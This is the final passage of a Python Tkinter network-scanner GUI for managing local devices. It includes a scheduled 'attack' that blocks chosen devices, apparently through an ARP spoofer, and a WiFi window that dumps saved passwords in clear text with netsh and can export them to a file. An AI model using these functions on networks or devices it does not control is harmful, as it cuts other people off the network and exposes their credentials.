    def show_menu(self,e):
        item=self.tree.identify_row(e.y)
        if item: self.tree.selection_set(item); self.menu.post(e.x_root,e.y_root)

    def copy_ip(self):
        s=self.tree.selection()
        if s: ip=self.tree.item(s[0])['values'][3]; self.root.clipboard_clear(); self.root.clipboard_append(ip); self.log(f"📋 {ip}","info")

    def copy_mac(self):
        s=self.tree.selection()
        if s: mac=self.tree.item(s[0])['values'][4]; self.root.clipboard_clear(); self.root.clipboard_append(mac); self.log(f"📋 {mac}","info")

    def open_browser(self):
        s=self.tree.selection()
        if s: ip=self.tree.item(s[0])['values'][3]; webbrowser.open(f"http://{ip}")

    def open_router(self):
        if self.router_ip: webbrowser.open(f"http://{self.router_ip}")



    # ── New feature launchers ─────────────────────────────────
    def web_preview(self):
        sel = self.tree.selection()
        if not sel: messagebox.showwarning("","Select a device!"); return
        v = self.tree.item(sel[0])['values']
        ip, name = v[3], v[2] or v[5]
        WebPreviewWindow(self.root, ip, name, self.th)

    def port_scan(self):
        sel = self.tree.selection()
        if not sel: messagebox.showwarning("","Select a device!"); return
        v = self.tree.item(sel[0])['values']
        ip, name = v[3], v[2] or v[5]
        PortScannerWindow(self.root, ip, name, self.th)


    def speed_test(self):
        SpeedTestWindow(self.root, self.th)

    def show_schedule(self):
        BlockScheduleWindow(self.root, self.devices, self.device_names, self.schedule_mgr, self.th, self._apply_schedules)

    def _apply_schedules(self):
        if not self.spoofer: self.log("⚠️ No spoofer — scan first","warning"); return
        active = self.schedule_mgr.get_active_now()
        for s in active:
            ip = s.get("ip"); mac = s.get("mac")
            if ip and mac and not self.spoofer.is_atk(ip):
                def _cb(ti, pk): pass
                def _rcb(ti): self.root.after(0, lambda: self._reconnected(ti))
                self.spoofer.start_attack(ip, mac, _cb, rcb=_rcb)
                self._set_status(ip, "⛔ SCHED", "blocked")
                self.log(f"📅 Schedule block: {s.get('name','?')} ({ip})", "warning")
        self.log(f"📅 Schedule check: {len(active)} active block(s)", "info")

    def _schedule_check_loop(self):
        self._apply_schedules()
        self.root.after(60000, self._schedule_check_loop)

    def assign_group(self):
        sel = self.tree.selection()
        if not sel: messagebox.showwarning("","Select a device!"); return
        v = self.tree.item(sel[0])['values']
        ip, mac, name = v[3], v[4], v[2] or v[5]
        current = self.group_mgr.get(mac)
        def _update(mac, group):
            for item in self.tree.get_children():
                vals = list(self.tree.item(item)['values'])
                if vals[4] == mac:
                    vals[6] = group
                    self.tree.item(item, values=vals)
                    break
            self.log(f"🧠 {name} → Group: {group}", "success")
        GroupDialog(self.root, ip, mac, name, current, self.group_mgr, self.th, _update)

    # ── WiFi scan ────────────────────────────────────────────
    def scan_wifi(self):
        win=tk.Toplevel(self.root); win.title("📡 WiFi Networks & Passwords"); win.geometry("900x650"); win.configure(bg=self.th["bg"])
        nb=ttk.Notebook(win); nb.pack(fill=tk.BOTH,expand=True,padx=10,pady=10)
        style=ttk.Style()
        style.configure("W.Treeview",background=self.th["bg"],foreground=self.th["fg"],fieldbackground=self.th["bg"],font=("Consolas",9),rowheight=25)
        style.configure("W.Treeview.Heading",background=self.th["bg3"],foreground=self.th["accent"],font=("Segoe UI",9,"bold"))
        th=self.th
        # Tab 1
        t1=tk.Frame(nb,bg=th["bg"]); nb.add(t1,text="📶 Available")
        tk.Label(t1,text="Nearby WiFi Networks",font=("Segoe UI",11,"bold"),bg=th["bg"],fg=th["accent"]).pack(pady=10)
        c1f=tk.Frame(t1,bg=th["bg"]); c1f.pack(fill=tk.BOTH,expand=True,padx=10,pady=5)
        c1=ttk.Treeview(c1f,columns=("SSID","Signal","Channel","Band","Security","BSSID"),show="headings",style="W.Treeview")
        for col,w in [("SSID",180),("Signal",70),("Channel",60),("Band",75),("Security",110),("BSSID",150)]:
            c1.heading(col,text=col); c1.column(col,width=w)
        sb1=ttk.Scrollbar(c1f,orient=tk.VERTICAL,command=c1.yview); c1.configure(yscrollcommand=sb1.set)
        c1.pack(side=tk.LEFT,fill=tk.BOTH,expand=True); sb1.pack(side=tk.RIGHT,fill=tk.Y)
        for tag,bg in [('excellent',th["row_on"]),('good',"#2d3d1a"),('fair',th["bg3"]),('weak',th["row_off"])]: c1.tag_configure(tag,background=bg)
        bf1=tk.Frame(t1,bg=th["bg"]); bf1.pack(fill=tk.X,padx=10,pady=8)
        nc=tk.Label(bf1,text="Networks: 0",font=("Segoe UI",10),bg=th["bg"],fg=th["fg2"]); nc.pack(side=tk.RIGHT,padx=10)
        # Tab 2
        t2=tk.Frame(nb,bg=th["bg"]); nb.add(t2,text="🔑 Passwords")
        tk.Label(t2,text="Saved WiFi Passwords",font=("Segoe UI",11,"bold"),bg=th["bg"],fg=th["accent"]).pack(pady=10)
        c2f=tk.Frame(t2,bg=th["bg"]); c2f.pack(fill=tk.BOTH,expand=True,padx=10,pady=5)
        c2=ttk.Treeview(c2f,columns=("SSID","Password","Security","Encryption","Band"),show="headings",style="W.Treeview")
        for col,w in [("SSID",160),("Password",190),("Security",110),("Encryption",85),("Band",100)]:
            c2.heading(col,text=col); c2.column(col,width=w)
        sb2=ttk.Scrollbar(c2f,orient=tk.VERTICAL,command=c2.yview); c2.configure(yscrollcommand=sb2.set)
        c2.pack(side=tk.LEFT,fill=tk.BOTH,expand=True); sb2.pack(side=tk.RIGHT,fill=tk.Y)
        for tag,bg in [('has_pw',th["row_on"]),('no_pw',th["bg3"]),('open',th["row_rt"])]: c2.tag_configure(tag,background=bg)
        bf2=tk.Frame(t2,bg=th["bg"]); bf2.pack(fill=tk.X,padx=10,pady=8)
        sc=tk.Label(bf2,text="Saved: 0",font=("Segoe UI",10),bg=th["bg"],fg=th["fg2"]); sc.pack(side=tk.RIGHT,padx=10)
        all_saved=[]
        def copy_pw():
            s=c2.selection()
            if s:
                pw=c2.item(s[0])['values'][1]
                if pw and pw not in ("N/A","Open Network"): win.clipboard_clear(); win.clipboard_append(pw); messagebox.showinfo("Copied","Password copied!")
        tk.Button(bf2,text="📋 Copy Password",font=("Segoe UI",9),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,command=copy_pw).pack(side=tk.LEFT,padx=5)
        def export_pw():
            from tkinter import filedialog
            fn=filedialog.asksaveasfilename(defaultextension=".txt",title="Export")
            if fn:
                with open(fn,'w',encoding='utf-8') as f:
                    for n in all_saved: f.write(f"SSID: {n.get('ssid')}\nPassword: {n.get('password','N/A')}\n\n")
                messagebox.showinfo("Done",f"Saved: {fn}")
        tk.Button(bf2,text="📄 Export",font=("Segoe UI",9),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,command=export_pw).pack(side=tk.LEFT,padx=5)

        def scan_avail():
            for i in c1.get_children(): c1.delete(i)
            def go():
                if platform.system()!="Windows": return
                r=subprocess.run(["netsh","wlan","show","networks","mode=bssid"],capture_output=True,text=True,encoding='utf-8',errors='ignore',creationflags=subprocess.CREATE_NO_WINDOW)
                nets=[]; cur={}
                for line in r.stdout.split('\n'):
                    line=line.strip()
                    if line.startswith('SSID') and ':' in line and 'BSSID' not in line:
                        if cur.get('ssid'): nets.append(cur)
                        cur={'ssid':line.split(':',1)[1].strip() or "(Hidden)"}
                    elif 'Authentication' in line: cur['auth']=line.split(':',1)[1].strip()
                    elif 'Signal' in line: cur['sig']=line.split(':',1)[1].strip()
                    elif 'Radio type' in line: r2=line.split(':',1)[1].strip(); cur['band']='5GHz' if '5' in r2 or 'ac' in r2 else '2.4GHz'
                    elif 'Channel' in line: cur['ch']=line.split(':',1)[1].strip()
                    elif 'BSSID' in line: cur['bssid']=line.split(':',1)[1].strip()
                if cur.get('ssid'): nets.append(cur)
                def sig_tag(s):
                    try: v=int(s.replace('%','')); return 'excellent' if v>=80 else 'good' if v>=60 else 'fair' if v>=40 else 'weak'
                    except: return 'fair'
                for n in nets:
                    t=sig_tag(n.get('sig','0%'))
                    win.after(0,lambda n=n,t=t:c1.insert("",tk.END,values=(n.get('ssid'),n.get('sig','?'),n.get('ch','?'),n.get('band','?'),n.get('auth','?'),n.get('bssid','?')),tags=(t,)))
                win.after(0,lambda:nc.config(text=f"Networks: {len(nets)}"))
            threading.Thread(target=go,daemon=True).start()

        def scan_saved():
            for i in c2.get_children(): c2.delete(i)
            all_saved.clear()
            def go():
                if platform.system()!="Windows": return
                r=subprocess.run(["netsh","wlan","show","profiles"],capture_output=True,text=True,encoding='utf-8',errors='ignore',creationflags=subprocess.CREATE_NO_WINDOW)
                pnames=re.findall(r"All User Profile\s*:\s*(.+)",r.stdout); sp=[]
                for pn in pnames:
                    pn=pn.strip()
                    try:
                        pr=subprocess.run(["netsh","wlan","show","profile",pn,"key=clear"],capture_output=True,text=True,encoding='utf-8',errors='ignore',creationflags=subprocess.CREATE_NO_WINDOW)
                        p={}
                        for line in pr.stdout.split('\n'):
                            line=line.strip()
                            if 'SSID name' in line and ':' in line: p['ssid']=line.split(':',1)[1].strip().strip('"')
                            elif 'Authentication' in line and ':' in line: p['auth']=line.split(':',1)[1].strip()
                            elif 'Cipher' in line and ':' in line: p['cipher']=line.split(':',1)[1].strip()
                            elif 'key content' in line.lower() and ':' in line:
                                pw=line.split(':',1)[1].strip()
                                if pw: p['password']=pw
                            elif 'Radio type' in line and ':' in line: p['band']=line.split(':',1)[1].strip()
                        if not p.get('ssid'): p['ssid']=pn
                        p['name']=pn; all_saved.append(p); sp.append(p)
                        pw=p.get('password',''); auth=p.get('auth','').lower()
                        if not pw: pw="Open Network" if 'open' in auth else "N/A"
                        tag='has_pw' if p.get('password') else ('open' if 'open' in auth else 'no_pw')
                        win.after(0,lambda p=p,pw=pw,t=tag:c2.insert("",tk.END,values=(p.get('ssid'),pw,p.get('auth','?'),p.get('cipher','?'),p.get('band','?')),tags=(t,)))
                    except: pass
                win.after(0,lambda:sc.config(text=f"Saved: {len(sp)}"))
            threading.Thread(target=go,daemon=True).start()

        tk.Button(bf1,text="🔄 Refresh",font=("Segoe UI",9,"bold"),bg=th["green"],fg="white",relief=tk.FLAT,command=scan_avail).pack(side=tk.LEFT,padx=5)
        scan_avail(); scan_saved()


def main():
    root=tk.Tk()
    app=NetworkScanner(root)
    def on_close():
        if app.spoofer: app.spoofer.stop_all(); time.sleep(0.4)
        root.destroy()
    root.protocol("WM_DELETE_WINDOW",on_close)
    root.mainloop()

if __name__=="__main__":
    main()